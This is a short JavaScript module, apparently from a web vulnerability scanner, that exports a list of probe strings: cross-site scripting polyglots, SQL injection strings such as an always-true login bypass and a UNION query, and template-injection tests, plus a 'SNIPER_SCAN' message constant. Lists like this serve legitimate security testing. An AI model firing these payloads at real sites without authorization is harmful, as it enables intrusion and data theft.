export const POLYGLOTS = [
    // XSS Polyglots
    `javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/"/+/onmouseover=1/+/[*/[]/+alert(1)//'>`,
    `"><img src=x onerror=alert(1)>`,
    `'"><iframe src=javascript:alert(1)>`,
    `"><script>alert(1)</script>`,
    // SQL Injection
    `' OR '1'='1`,
    `' UNION SELECT 1, version() --`,
    `admin' --`,
    // SSTI (Template Injection)
    `{{7*7}}`,
    `\${7*7}`,
    `<%= 7*7 %>`
];

export const MSG_SNIPER_SCAN = 'SNIPER_SCAN';
